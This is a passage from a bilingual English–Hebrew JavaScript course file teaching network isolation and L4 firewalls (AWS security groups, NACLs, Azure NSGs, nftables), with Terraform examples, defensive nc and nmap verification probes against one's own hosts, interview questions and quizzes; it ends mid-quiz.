<p>אחר כך מבקשים מה-analyzer של הענן להוכיח את השלילה במתמטיקה במקום ב-probes. למשל AWS Reachability Analyzer מ-ENI של dev ל-ENI של ה-RDS ב-prod: התשובה צריכה להיות <code>NetworkPathFound: false</code>, עם הסבר בסגנון "no route to destination in the TGW route table". שלב 8 מראה את הפקודות המלאות.</p>`
        )
      }
    ],
    diagram: `                 internet
                    |
               [ IGW ]
                    |
   public  10.20.0.0/22   [ALB] [NAT GW]      rt: 0/0 -> igw
                    |        ^
   app     10.20.16.0/20  [nodes/pods] ------+   rt: 0/0 -> nat
                    |
   data    10.20.64.0/22  [RDS] [Redis]          rt: local only (no 0/0)

   TGW:  rt-prod {prod-a, prod-b, shared}   rt-dev {dev, shared}   => prod X dev`,
    handsOn: [
      { cmd: "aws ec2 describe-route-tables --query 'RouteTables[].{rt:RouteTableId,subnets:Associations[].SubnetId,routes:Routes[].DestinationCidrBlock}'", what: T("Dump every route table with its subnets and destinations. Look for 0.0.0.0/0 on subnets that hold data.", "להציג כל route table עם ה-subnets והיעדים שלה. מחפשים 0.0.0.0/0 על subnets שמחזיקים data.") },
      { cmd: "aws ec2 get-transit-gateway-route-table-associations --transit-gateway-route-table-id tgw-rtb-0prod", what: T("See which VPC attachments use the prod TGW route table. A dev attachment here is a hole between environments.", "לראות אילו attachments של VPC משתמשים ב-route table של prod ב-TGW. Attachment של dev כאן הוא חור בין סביבות.") },
      { cmd: "ip route get 10.20.64.10", what: T("On a Linux host, ask the kernel which route and interface it would use for a destination, before blaming the firewall.", "על מכונת Linux, לשאול את ה-kernel באיזה route וממשק הוא היה משתמש ליעד, לפני שמאשימים את ה-firewall.") },
      { cmd: "curl -sS -m 5 https://checkip.amazonaws.com", what: T("From a private subnet: prints the NAT gateway's public IP (allowed). From an isolated subnet: must time out.", "מ-subnet פרטי: מדפיס את ה-IP הציבורי של ה-NAT gateway (מותר). מ-subnet מבודד: חייב להיגמר ב-timeout.") }
    ],
    mnemonic: T(
      "\"No road, no guard needed.\" Public = route to IGW, private = route to NAT, isolated = no route. Peering doesn't chain; TGW route tables are your segments.",
      "\"אין כביש, אין צורך בשומר.\" Public = route ל-IGW, private = route ל-NAT, isolated = אין route. Peering לא משתרשר; ה-route tables של ה-TGW הם הסגמנטים שלך."
    ),
    pitfalls: [
      T("Believing subnets inside one VPC are isolated from each other. The local route connects them all; you need security groups between tiers.", "להאמין ש-subnets באותו VPC מבודדים זה מזה. ה-route של local מחבר את כולם; צריך security groups בין השכבות."),
      T("Giving the data subnet a NAT route 'for patches'. Use VPC endpoints or a patch repository mirror instead, and keep the data tier with no way out.", "לתת ל-subnet של ה-data route ל-NAT 'בשביל עדכונים'. תשתמש ב-VPC endpoints או ב-mirror של repository, ותשאיר לשכבת ה-data בלי שום יציאה."),
      T("One TGW route table for everything: every VPC can route to every other, and SGs that allow the VPC range become a prod/dev bridge.", "Route table אחת ב-TGW לכל דבר: כל VPC יכול לנתב לכל VPC אחר, ו-SGs שמרשים את טווח ה-VPC הופכים לגשר בין prod ל-dev."),
      T("Overlapping CIDRs between environments, 'fixed' later with a broad 10.0.0.0/8 route that connects everything.", "CIDRs חופפים בין סביבות, ש'מתוקנים' אחר כך עם route רחב של 10.0.0.0/8 שמחבר את הכול.")
    ],
    interview: [
      {
        q: T("What makes a subnet public in AWS, and how do you guarantee a database can never be reached from the internet?", "מה הופך subnet לציבורי ב-AWS, ואיך מבטיחים ש-DB לא יהיה נגיש מהאינטרנט אף פעם?"),
        a: T("A subnet is public when its route table sends 0.0.0.0/0 to an Internet Gateway. For the DB: put it in an isolated subnet group with no default route, PubliclyAccessible=false, an SG that only allows the app SG on 5432, and a policy-as-code check plus a Reachability Analyzer test in CI that fail if any of these drift.", "Subnet ציבורי כשה-route table שלו שולח 0.0.0.0/0 ל-Internet Gateway. ל-DB: לשים אותו ב-subnet group מבודד בלי default route, עם PubliclyAccessible=false ו-SG שמרשה רק את ה-SG של האפליקציה על 5432, ולהוסיף בדיקת policy-as-code ובדיקת Reachability Analyzer ב-CI שנכשלות אם משהו מאלה זז.")
      },
      {
        q: T("Peering or Transit Gateway for 40 VPCs across prod and dev?", "Peering או Transit Gateway עבור 40 VPC-ים ב-prod וב-dev?"),
        a: T("Transit Gateway. Full-mesh peering needs n(n-1)/2 = 780 connections and route updates everywhere. With a TGW you attach each VPC once and use separate route tables per segment (prod, dev, shared) so isolation is explicit. Keep peering for a few high-bandwidth pairs where TGW data processing cost matters.", "Transit Gateway. Full mesh של peering צריך n(n-1)/2 = 780 חיבורים ועדכוני routes בכל מקום. עם TGW מחברים כל VPC פעם אחת ומשתמשים ב-route tables נפרדות לכל סגמנט (prod, dev, shared), כך שהבידוד מפורש. Peering שומרים לכמה זוגות עם הרבה bandwidth, שבהם עלות עיבוד ה-data של ה-TGW משמעותית.")
      }
    ],
    quiz: [
      {
        q: T("A VPC has subnets app and data with no NACLs and an SG that allows the whole VPC CIDR. Can app reach data?", "ב-VPC יש subnets בשם app ו-data, בלי NACLs, ו-SG שמרשה את כל ה-CIDR של ה-VPC. האם app מגיע ל-data?"),
        options: [T("No, different subnets are isolated", "לא, subnets שונים מבודדים"), T("Yes: the local route connects all subnets, and the SG allows it", "כן: ה-route של local מחבר את כל ה-subnets, וה-SG מרשה"), T("Only through the NAT gateway", "רק דרך ה-NAT gateway"), T("Only if peering is configured", "רק אם מוגדר peering")],
        answer: 1,
        explain: T("The local route can't be removed. Isolation between tiers inside a VPC comes from SGs (and optionally NACLs), not from routing.", "אי אפשר למחוק את ה-route של local. בידוד בין שכבות בתוך VPC מגיע מ-SGs (ואופציונלית NACLs), לא מ-routing.")
      },
      {
        q: T("VPC A peers with B, B peers with C. Can a host in A reach C?", "VPC A מחובר ב-peering ל-B, ו-B מחובר ל-C. האם מכונה ב-A מגיעה ל-C?"),
        options: [T("Yes, through B", "כן, דרך B"), T("No: VPC peering is non-transitive", "לא: VPC peering לא טרנזיטיבי"), T("Yes, if B has a NAT gateway", "כן, אם ל-B יש NAT gateway"), T("Only for ICMP", "רק ל-ICMP")],
        answer: 1,
        explain: T("Peering doesn't do transit routing. To connect A and C you need a direct peering or a Transit Gateway with routes that allow it.", "Peering לא עושה transit routing. כדי לחבר את A ו-C צריך peering ישיר או Transit Gateway עם routes שמאפשרים את זה.")
      },
      {
        q: T("From a host in the data subnet, `curl https://ifconfig.me` returns an IP address. What's wrong?", "ממכונה ב-subnet של ה-data, הפקודה `curl https://ifconfig.me` מחזירה כתובת IP. מה לא בסדר?"),
        options: [T("Nothing, that's normal", "כלום, זה תקין"), T("The data subnet has a default route (NAT or IGW) it shouldn't have", "ל-subnet של ה-data יש default route (ל-NAT או ל-IGW) שלא אמור להיות לו"), T("DNS is misconfigured", "ה-DNS מוגדר לא נכון"), T("The SG is stateless", "ה-SG הוא stateless")],
        answer: 1,
        explain: T("An isolated subnet must have no route to 0.0.0.0/0, so the request should time out.", "ל-subnet מבודד אסור שיהיה route ל-0.0.0.0/0, אז הבקשה הייתה צריכה להיגמר ב-timeout.")
      }
    ],
    playground: "cidr",
    related: ["net-vpc", "net-ip-cidr", "net-nat-conntrack", "iso-1-l2", "iso-3-l4-firewalls"]
  });

  // ------------------------------------------------------------------ iso-3: L4
  INFRA.lessons.push({
    id: "iso-3-l4-firewalls",
    track: "networking",
    order: 143,
    icon: "🚧",
    level: 2,
    minutes: 15,
    title: T("Isolation step 3: L4 firewalls (SGs, NACLs, NSGs, nftables)", "בידוד שלב 3: firewalls ב-L4 (SGs, NACLs, NSGs, nftables)"),
    tldr: T(
      "L4 rules decide on IP, protocol and port. Security groups and NSGs are stateful (replies flow back automatically) and should reference each other instead of CIDRs; NACLs are stateless and need ephemeral ports open for replies; host firewalls (nftables) are the last wall on the machine itself. Always default deny, always test from the wrong side.",
      "חוקי L4 מחליטים לפי IP, פרוטוקול ו-port. Security groups ו-NSGs הם stateful (תשובות חוזרות אוטומטית) וצריכים להפנות אחד לשני במקום ל-CIDRs; NACLs הם stateless וצריכים ephemeral ports פתוחים בשביל התשובות; ו-firewall על המכונה (nftables) הוא הקיר האחרון על המכונה עצמה. תמיד default deny, ותמיד לבדוק מהצד הלא נכון."
    ),
    analogy: T(
      "A stateful firewall is a doorman with a memory: he lets you out, remembers your face, and lets you back in without asking. A stateless firewall is a turnstile that reads every ticket in both directions: if you didn't buy a return ticket (ephemeral ports), you're stuck outside. Referencing a security group instead of an IP is like a guest list by job title ('anyone from Accounting') instead of by name.",
      "Firewall שהוא stateful הוא שוער עם זיכרון: הוא נותן לך לצאת, זוכר את הפנים שלך, ומכניס אותך בחזרה בלי לשאול. Firewall שהוא stateless הוא קרוסלת כניסה שבודקת כל כרטיס בשני הכיוונים: אם לא קנית כרטיס חזור (ephemeral ports), אתה נשאר בחוץ. הפניה ל-security group במקום ל-IP היא כמו רשימת אורחים לפי תפקיד ('כל מי שמהנהלת חשבונות') במקום לפי שם."
    ),
    sections: [
      {
        h: T("Stateful vs stateless, and why ephemeral ports matter", "Stateful מול stateless, ולמה ephemeral ports חשובים"),
        body: T(
          `<p>A TCP connection has two directions. The client uses a random <strong>ephemeral source port</strong> (Linux default range <code>32768-60999</code>, Windows <code>49152-65535</code>, AWS recommends allowing <code>1024-65535</code> to cover all clients) and the server replies to it.</p>
<ul>
<li><strong>Stateful</strong> (AWS security groups, Azure NSGs, GCP firewall rules, nftables with <code>ct state</code>): the firewall tracks the connection (conntrack). Allow inbound 5432 and the reply is allowed automatically. You only write rules for who <em>starts</em> the connection.</li>
<li><strong>Stateless</strong> (AWS NACLs, many hardware ACLs): every packet is judged alone. Allowing inbound 5432 to the DB subnet is not enough; you must also allow outbound to <code>1024-65535</code> back to the app subnet, or the replies are dropped.</li>
</ul>
<pre>NACL for the data subnet (evaluated lowest number first, first match wins)
Inbound
 100  ALLOW  tcp  5432         from 10.20.16.0/20   (app tier)
 *    DENY   all  all          from 0.0.0.0/0
Outbound
 100  ALLOW  tcp  1024-65535   to   10.20.16.0/20   (replies to app)
 *    DENY   all  all          to   0.0.0.0/0</pre>
<p>Use stateful groups as your <strong>real policy</strong> and NACLs only as a coarse, rarely-changed guardrail (for example "the data subnet never talks to the public subnet"). Writing fine-grained policy in NACLs leads to a numbered list nobody dares touch.</p>`,
          `<p>לחיבור TCP יש שני כיוונים. ה-client משתמש ב-<strong>ephemeral source port</strong> אקראי (הטווח ברירת המחדל ב-Linux הוא <code>32768-60999</code>, ב-Windows <code>49152-65535</code>, ו-AWS ממליצים לאפשר <code>1024-65535</code> כדי לכסות כל client) והשרת עונה אליו.</p>
<ul>
<li><strong>Stateful</strong> (AWS security groups, Azure NSGs, חוקי firewall ב-GCP, ו-nftables עם <code>ct state</code>): ה-firewall עוקב אחרי החיבור (conntrack). מאפשרים inbound ל-5432 והתשובה מותרת אוטומטית. כותבים חוקים רק לגבי מי <em>פותח</em> את החיבור.</li>
<li><strong>Stateless</strong> (AWS NACLs, הרבה ACLs בחומרה): כל packet נשפט לבד. לאפשר inbound ל-5432 ל-subnet של ה-DB לא מספיק; צריך לאפשר גם outbound ל-<code>1024-65535</code> חזרה ל-subnet של האפליקציה, אחרת התשובות נזרקות.</li>
</ul>
<pre>NACL for the data subnet (evaluated lowest number first, first match wins)
Inbound
 100  ALLOW  tcp  5432         from 10.20.16.0/20   (app tier)
 *    DENY   all  all          from 0.0.0.0/0
Outbound
 100  ALLOW  tcp  1024-65535   to   10.20.16.0/20   (replies to app)
 *    DENY   all  all          to   0.0.0.0/0</pre>
<p>תשתמש ב-groups שהם stateful בתור <strong>ה-policy האמיתי</strong>, וב-NACLs רק בתור מעקה גס שכמעט לא משתנה (למשל "ה-subnet של ה-data אף פעם לא מדבר עם ה-subnet הציבורי"). Policy מפורט ב-NACLs נגמר ברשימה ממוספרת שאף אחד לא מעז לגעת בה.</p>`
        )
      },
      {
        h: T("Security groups that follow the workload", "Security groups שעוקבים אחרי ה-workload"),
        body: T(
          `<p>The best SG rule has no IP address in it. Reference the <strong>source security group</strong>: "allow 5432 from anything that wears sg-app". Instances come and go, autoscaling changes IPs, the rule stays correct.</p>
<pre>resource "aws_security_group" "db" {
  name   = "orders-db"
  vpc_id = var.vpc_id
  # no ingress blocks here: rules below, so nothing is open by accident
}
resource "aws_vpc_security_group_ingress_rule" "db_from_app" {
  security_group_id            = aws_security_group.db.id
  referenced_security_group_id = aws_security_group.app.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}
resource "aws_vpc_security_group_egress_rule" "app_to_db" {
  security_group_id            = aws_security_group.app.id
  referenced_security_group_id = aws_security_group.db.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}</pre>
<p>Two details people miss:</p>
<ul>
<li><strong>Egress matters.</strong> A new AWS SG allows all outbound by default. Restricting egress on app SGs (to the DB SG, the proxy, the endpoints) is what stops a compromised app from scanning the VPC.</li>
<li><strong>SGs only allow</strong>, there is no deny rule. Multiple SGs on one ENI are a union of allows. One "temporary" SG with <code>0.0.0.0/0 all</code> attached next to a perfect one wins.</li>
</ul>
<p><strong>Azure</strong> works similarly but with priorities: NSG rules have priority 100-4096 (lower first), plus default rules at 65000+ including <code>AllowVnetInBound</code>, which allows all traffic inside the VNet. So on Azure you must add your own <code>DenyVnetInBound</code> at e.g. priority 4000 to get real default deny between subnets. <strong>Application Security Groups</strong> (ASGs) are Azure's "reference a group, not an IP": <code>source: asg-app, destination: asg-db, port 1433</code>.</p>
<blockquote>⚠️ Production tip: grep your Terraform for <code>0.0.0.0/0</code> on anything that isn't a public load balancer, and for <code>cidr_blocks = [var.vpc_cidr]</code>. "Allow the whole VPC" quietly undoes everything else you built.</blockquote>`,
          `<p>חוק SG הכי טוב הוא חוק בלי כתובת IP. מפנים ל-<strong>security group של המקור</strong>: "לאפשר 5432 מכל מה שלובש את sg-app". Instances באים והולכים, autoscaling משנה כתובות IP, והחוק נשאר נכון.</p>
<pre>resource "aws_security_group" "db" {
  name   = "orders-db"
  vpc_id = var.vpc_id
  # no ingress blocks here: rules below, so nothing is open by accident
}
resource "aws_vpc_security_group_ingress_rule" "db_from_app" {
  security_group_id            = aws_security_group.db.id
  referenced_security_group_id = aws_security_group.app.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}
resource "aws_vpc_security_group_egress_rule" "app_to_db" {
  security_group_id            = aws_security_group.app.id
  referenced_security_group_id = aws_security_group.db.id
  ip_protocol = "tcp"
  from_port   = 5432
  to_port     = 5432
}</pre>
<p>שני פרטים שאנשים מפספסים:</p>
<ul>
<li><strong>Egress חשוב.</strong> SG חדש ב-AWS מרשה כל יציאה כברירת מחדל. הגבלת egress ב-SGs של האפליקציה (ל-SG של ה-DB, ל-proxy, ל-endpoints) היא מה שעוצר אפליקציה פרוצה מלסרוק את ה-VPC.</li>
<li><strong>SGs רק מאפשרים</strong>, אין חוק deny. כמה SGs על ENI אחד הם איחוד של allows. SG "זמני" אחד עם <code>0.0.0.0/0 all</code> שמחובר ליד SG מושלם, מנצח.</li>
</ul>
<p>ב-<strong>Azure</strong> זה עובד דומה, אבל עם עדיפויות: לחוקי NSG יש priority בין 100 ל-4096 (הנמוך קודם), ובנוסף חוקי ברירת מחדל מ-65000 ומעלה, כולל <code>AllowVnetInBound</code> שמרשה כל תעבורה בתוך ה-VNet. לכן ב-Azure צריך להוסיף <code>DenyVnetInBound</code> משלך, למשל ב-priority 4000, כדי לקבל default deny אמיתי בין subnets. <strong>Application Security Groups</strong> (ASGs) הם הדרך של Azure "להפנות לקבוצה ולא ל-IP": <code>source: asg-app, destination: asg-db, port 1433</code>.</p>
<blockquote>⚠️ טיפ לפרודקשן: תעשה grep ב-Terraform על <code>0.0.0.0/0</code> בכל מה שהוא לא load balancer ציבורי, ועל <code>cidr_blocks = [var.vpc_cidr]</code>. "לאפשר את כל ה-VPC" מבטל בשקט את כל השאר שבנית.</blockquote>`
        )
      },
      {
        h: T("Host firewalls: nftables and iptables as the last wall", "Firewall על המכונה: nftables ו-iptables בתור הקיר האחרון"),
        body: T(
          `<p>Cloud firewalls sit outside the VM; a host firewall runs in the kernel of the machine itself. It's an <strong>independent</strong> wall (different owner, different tool), it works on-prem and on bare metal, and it can filter traffic between processes on the same subnet that never touches a cloud firewall.</p>
<pre>#!/usr/sbin/nft -f
flush ruleset
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;     # default deny
    ct state established,related accept                 # stateful replies
    ct state invalid drop
    iif "lo" accept
    ip saddr 10.20.0.0/22  tcp dport 8080 accept         # only from the LB subnet
    ip saddr 10.0.0.0/20   tcp dport 22   accept         # SSH only from shared/bastion
    icmp type echo-request limit rate 5/second accept
    log prefix "nft-drop " counter drop
  }
  chain output {
    type filter hook output priority 0; policy accept;   # tighten in step 7
  }
}</pre>
<p>The iptables equivalent of the important lines: <code>iptables -P INPUT DROP</code>, <code>iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT</code>, <code>iptables -A INPUT -s 10.20.0.0/22 -p tcp --dport 8080 -j ACCEPT</code>.</p>
<p><strong>DROP vs REJECT</strong>: DROP gives the caller a timeout (looks like nothing is there, slows scanners); REJECT sends an RST or ICMP unreachable (fast failure, friendlier inside your own network). Pick DROP at edges, REJECT inside if you want faster error messages.</p>
<blockquote>⚠️ Production tip: always load host rules with a safety net when working over SSH, e.g. <code>nft -f rules.nft; sleep 60; nft flush ruleset</code> in a <code>tmux</code>, and cancel the flush once you've confirmed you can still log in. Locking yourself out of 300 hosts with one Ansible run is a rite of passage you can skip.</blockquote>`,
          `<p>Firewalls בענן יושבים מחוץ ל-VM; firewall על המכונה רץ ב-kernel של המכונה עצמה. זה קיר <strong>בלתי תלוי</strong> (בעלים אחר, כלי אחר), הוא עובד ב-on-prem וב-bare metal, והוא יכול לסנן תעבורה בין תהליכים באותו subnet, תעבורה שאף פעם לא נוגעת ב-firewall של הענן.</p>
<pre>#!/usr/sbin/nft -f
flush ruleset
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;     # default deny
    ct state established,related accept                 # stateful replies
    ct state invalid drop
    iif "lo" accept
    ip saddr 10.20.0.0/22  tcp dport 8080 accept         # only from the LB subnet
    ip saddr 10.0.0.0/20   tcp dport 22   accept         # SSH only from shared/bastion
    icmp type echo-request limit rate 5/second accept
    log prefix "nft-drop " counter drop
  }
  chain output {
    type filter hook output priority 0; policy accept;   # tighten in step 7
  }
}</pre>
<p>המקבילה ב-iptables לשורות החשובות: <code>iptables -P INPUT DROP</code>, ואז <code>iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT</code>, ואז <code>iptables -A INPUT -s 10.20.0.0/22 -p tcp --dport 8080 -j ACCEPT</code>.</p>
<p><strong>DROP מול REJECT</strong>: DROP נותן ל-caller timeout (נראה כאילו אין שם כלום, ומאט סורקים); REJECT שולח RST או ICMP unreachable (כישלון מהיר, נוח יותר ברשת הפנימית שלך). תבחר DROP בקצוות, ו-REJECT בפנים אם אתה רוצה הודעות שגיאה מהירות.</p>
<blockquote>⚠️ טיפ לפרודקשן: תמיד תטען חוקים על מכונה עם רשת ביטחון כשאתה עובד דרך SSH, למשל <code>nft -f rules.nft; sleep 60; nft flush ruleset</code> בתוך <code>tmux</code>, ותבטל את ה-flush אחרי שווידאת שאתה עדיין יכול להתחבר. לנעול את עצמך מחוץ ל-300 מכונות בהרצה אחת של Ansible זה טקס חניכה שאפשר לדלג עליו.</blockquote>`
        )
      },
      {
        h: T("Prove it: one allowed port, everything else silent", "להוכיח שזה עובד: port אחד מותר, וכל השאר שקט"),
        body: T(
          `<p>For each tier, run the same three probes from three places: the allowed source, a wrong source in the same VPC, and outside.</p>
<pre># from an app-tier host (sg-app)  -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
Connection to 10.20.64.10 5432 port [tcp/postgresql] succeeded!     # MUST SUCCEED

# from a public-subnet host or a CI runner (no sg-app) -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
nc: connect to 10.20.64.10 port 5432 (tcp) timed out                 # MUST FAIL

# port sweep of the DB from the app tier: only 5432 may be open
$ nmap -Pn -p- --min-rate 2000 10.20.64.10
PORT     STATE    SERVICE
5432/tcp open     postgresql
All other 65534 ports: filtered                                       # "filtered" = dropped by SG</pre>
<p>Read nmap's states the same way as in step 0: <code>open</code> (allowed and listening), <code>closed</code> (packets arrive, nothing listens: the firewall is <em>not</em> blocking), <code>filtered</code> (no answer: a firewall dropped it).</p>
<p>And verify the rule itself, not only the effect. On a host: <code>nft list ruleset</code> and watch the drop counter grow while you probe from the wrong source. In AWS: confirm that the DB SG has no CIDR-based rules at all:</p>
<pre>$ aws ec2 describe-security-group-rules --filters Name=group-id,Values=sg-0db \\
    --query 'SecurityGroupRules[?!IsEgress].[CidrIpv4,ReferencedGroupInfo.GroupId,FromPort]' --output text
None    sg-0app    5432          # only a reference to sg-app, no CIDR</pre>
<p>Try the <strong>firewall simulator</strong> below: order rules, then fire test packets and watch which rule matches first.</p>`,
          `<p>לכל שכבה מריצים את אותן שלוש בדיקות משלושה מקומות: מקור מותר, מקור לא נכון באותו VPC, ומבחוץ.</p>
<pre># from an app-tier host (sg-app)  -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
Connection to 10.20.64.10 5432 port [tcp/postgresql] succeeded!     # MUST SUCCEED

# from a public-subnet host or a CI runner (no sg-app) -&gt; DB
$ nc -zv -w 3 10.20.64.10 5432
nc: connect to 10.20.64.10 port 5432 (tcp) timed out                 # MUST FAIL

# port sweep of the DB from the app tier: only 5432 may be open
$ nmap -Pn -p- --min-rate 2000 10.20.64.10
PORT     STATE    SERVICE
5432/tcp open     postgresql
All other 65534 ports: filtered                                       # "filtered" = dropped by SG</pre>
<p>קוראים את המצבים של nmap כמו בשלב 0: <code>open</code> (מותר ומישהו מאזין), <code>closed</code> (ה-packets מגיעים ואף אחד לא מאזין: ה-firewall <em>לא</em> חוסם), <code>filtered</code> (אין תשובה: firewall זרק את זה).</p>
<p>ובודקים גם את החוק עצמו, לא רק את התוצאה. על מכונה: <code>nft list ruleset</code>, ותסתכל על מונה ה-drop שעולה בזמן שאתה בודק מהמקור הלא נכון. ב-AWS: לוודא של-SG של ה-DB אין בכלל חוקים מבוססי CIDR:</p>
<pre>$ aws ec2 describe-security-group-rules --filters Name=group-id,Values=sg-0db \\
    --query 'SecurityGroupRules[?!IsEgress].[CidrIpv4,ReferencedGroupInfo.GroupId,FromPort]' --output text
None    sg-0app    5432          # only a reference to sg-app, no CIDR</pre>
<p>נסה את <strong>סימולטור ה-firewall</strong> למטה: תסדר חוקים, תשלח packets לבדיקה, ותראה איזה חוק תופס ראשון.</p>`
        )
      }
    ],
    diagram: `  client 10.20.17.5:51734  --SYN dport 5432-->  db 10.20.64.10:5432
                           <--SYN/ACK dport 51734--
  SG (stateful):   allow in 5432 from sg-app            reply auto-allowed
  NACL (stateless): in  100 allow 5432 from 10.20.16.0/20
                    out 100 allow 1024-65535 to 10.20.16.0/20   <- forget this = timeouts
  host nftables:   policy drop; ct established accept; saddr LB tcp 8080 accept`,
    handsOn: [
      { cmd: "nmap -Pn -p- --min-rate 2000 <db-ip>", what: T("Sweep all 65,535 TCP ports from an allowed host. Exactly the expected ports should be 'open'; the rest 'filtered'.", "לסרוק את כל 65,535 ה-ports של TCP ממכונה מורשית. בדיוק ה-ports הצפויים צריכים להיות 'open', וכל השאר 'filtered'.") },
      { cmd: "aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values=0.0.0.0/0 --query 'SecurityGroups[].[GroupId,GroupName]' --output table", what: T("Find every SG open to the whole internet. Anything that isn't a public load balancer is a finding.", "למצוא כל SG שפתוח לכל האינטרנט. כל מה שהוא לא load balancer ציבורי הוא ממצא.") },
      { cmd: "sudo nft list ruleset ; sudo nft list chain inet filter input -a", what: T("Show the live host firewall with rule handles and counters. Watch the drop counter while probing from a wrong source.", "להציג את ה-firewall החי על המכונה עם handles ומונים. תסתכל על מונה ה-drop בזמן שאתה בודק ממקור לא נכון.") },
      { cmd: "az network nic list-effective-nsg -g rg-prod -n vm-db-nic", what: T("Azure: show the effective NSG rules on a NIC (subnet NSG and NIC NSG combined, including the default AllowVnetInBound).", "Azure: להציג את חוקי ה-NSG האפקטיביים על NIC (ה-NSG של ה-subnet ושל ה-NIC ביחד, כולל ה-AllowVnetInBound של ברירת המחדל).") }
    ],
    mnemonic: T(
      "\"SGs remember, NACLs don't.\" Reference groups, not IPs. nmap: open = allowed, closed = reachable, filtered = walled.",
      "\"SGs זוכרים, NACLs לא.\" מפנים ל-groups, לא לכתובות IP. ב-nmap: open = מותר, closed = נגיש, filtered = מאחורי קיר."
    ),
    pitfalls: [
      T("Adding an inbound NACL rule but forgetting outbound ephemeral ports: the SYN arrives, the SYN/ACK is dropped, the client sees a timeout.", "להוסיף חוק NACL נכנס ולשכוח את ה-ephemeral ports ביציאה: ה-SYN מגיע, ה-SYN/ACK נזרק, וה-client רואה timeout."),
      T("Leaving the default 'allow all outbound' on app SGs. A compromised app can then scan and reach every port in the VPC.", "להשאיר את ה-'allow all outbound' של ברירת המחדל ב-SGs של האפליקציה. אפליקציה פרוצה יכולה אז לסרוק ולהגיע לכל port ב-VPC."),
      T("On Azure, forgetting the default AllowVnetInBound rule: without an explicit deny at a lower priority number, all subnets in the VNet can talk.", "ב-Azure, לשכוח את חוק ה-AllowVnetInBound של ברירת המחדל: בלי deny מפורש עם מספר priority נמוך יותר, כל ה-subnets ב-VNet יכולים לדבר."),
      T("Attaching an extra 'debug' SG with broad rules. SG rules are a union: the broadest one wins, and it's rarely removed.", "לחבר SG נוסף 'לדיבאג' עם חוקים רחבים. חוקי SG הם איחוד: הרחב ביותר מנצח, ובדרך כלל אף אחד לא מסיר אותו.")
    ],
    interview: [
      {
        q: T("Security group vs NACL: which do you use for what?", "Security group מול NACL: במה משתמשים למה?"),
        a: T("Security groups are stateful, attach to ENIs, allow-only, and can reference other SGs: they're the real per-workload policy. NACLs are stateless, attach to subnets, ordered with allow and deny, and need ephemeral ports for replies: use them as a coarse subnet guardrail or to quickly block a bad CIDR, not for detailed policy.", "Security groups הם stateful, מחוברים ל-ENIs, רק allow, ויכולים להפנות ל-SGs אחרים: הם ה-policy האמיתי לכל workload. NACLs הם stateless, מחוברים ל-subnets, מסודרים עם allow ו-deny, וצריכים ephemeral ports לתשובות: משתמשים בהם כמעקה גס ל-subnet או כדי לחסום מהר CIDR רע, לא בשביל policy מפורט.")
      },
      {
        q: T("nmap shows port 6379 as 'closed' on your Redis host from a web server. Is Redis isolated from the web tier?", "nmap מראה את port 6379 כ-'closed' על מכונת ה-Redis שלך, כשסורקים משרת web. האם Redis מבודד משכבת ה-web?"),
        a: T("No. 'Closed' means the probe reached the host and got an RST: the network path is open, Redis just isn't listening (or a host REJECT). Isolation should show 'filtered' (dropped). Fix the SG so only the app SG can reach 6379.", "לא. 'Closed' אומר שהבדיקה הגיעה למכונה וקיבלה RST: המסלול ברשת פתוח, רק ש-Redis לא מאזין (או REJECT על המכונה). בידוד צריך להראות 'filtered' (נזרק). מתקנים את ה-SG כך שרק ה-SG של האפליקציה יגיע ל-6379.")
      }
    ],
    quiz: [
      {
        q: T("You add NACL inbound rule 'allow tcp 5432 from app subnet' to the DB subnet. Clients now time out. Why?", "הוספת ל-subnet של ה-DB חוק NACL נכנס 'allow tcp 5432 from app subnet'. עכשיו ה-clients מקבלים timeout. למה?"),
        options: [T("Postgres needs UDP too", "Postgres צריך גם UDP"), T("NACLs are stateless: outbound replies to ephemeral ports 1024-65535 aren't allowed", "NACLs הם stateless: התשובות היוצאות ל-ephemeral ports בטווח 1024-65535 לא מותרות"), T("NACL rules take an hour to apply", "לוקח שעה עד שחוקי NACL נכנסים לתוקף"), T("The SG overrides the NACL", "ה-SG דורס את ה-NACL")],
        answer: 1,
        explain: T("Each packet is evaluated alone. The reply leaves the DB subnet toward the client's ephemeral port and needs its own outbound allow.", "כל packet נבדק לבד. התשובה יוצאת מה-subnet של ה-DB לכיוון ה-ephemeral port של ה-client, וצריכה allow יוצא משלה.")
      },
      {
        q: T("Best way to let the app tier reach the DB in AWS?", "מה הדרך הכי טובה לאפשר לשכבת האפליקציה להגיע ל-DB ב-AWS?"),
        options: [T("Allow 5432 from the VPC CIDR", "לאפשר 5432 מה-CIDR של ה-VPC"), T("Allow 5432 from 0.0.0.0/0, the DB has a password", "לאפשר 5432 מ-0.0.0.0/0, יש ל-DB סיסמה"), T("Allow 5432 from the app's security group (SG reference)", "לאפשר 5432 מה-security group של האפליקציה (הפניה ל-SG)"), T("Allow all ports from the app subnet", "לאפשר את כל ה-ports מה-subnet של האפליקציה")],
        answer: 2,
        explain: T("An SG reference follows the workload as instances scale and excludes everything else in the VPC.", "הפניה ל-SG עוקבת אחרי ה-workload כשה-instances גדלים וקטנים, ומשאירה בחוץ את כל השאר ב-VPC.")
      },
      {
        q: T("Azure: you created an NSG with one rule 'allow 1433 from asg-app' on the DB subnet. Can a VM in another subnet of the same VNet reach the DB on 22?", "Azure: יצרת NSG עם חוק אחד 'allow 1433 from asg-app' על ה-subnet של ה-DB. האם VM ב-subnet אחר באותו VNet מגיע ל-DB על port 22?"),
        options: [T("No, NSGs are default deny", "לא, NSGs הם default deny"), T("Yes: the default rule AllowVnetInBound (65000) allows all VNet traffic", "כן: חוק ברירת המחדל AllowVnetInBound (65000) מרשה כל תעבורה בתוך ה-VNet"), T("Only if peering exists", "רק אם יש peering"), T("Only over ICMP", "רק ב-ICMP")],
        answer: 1,
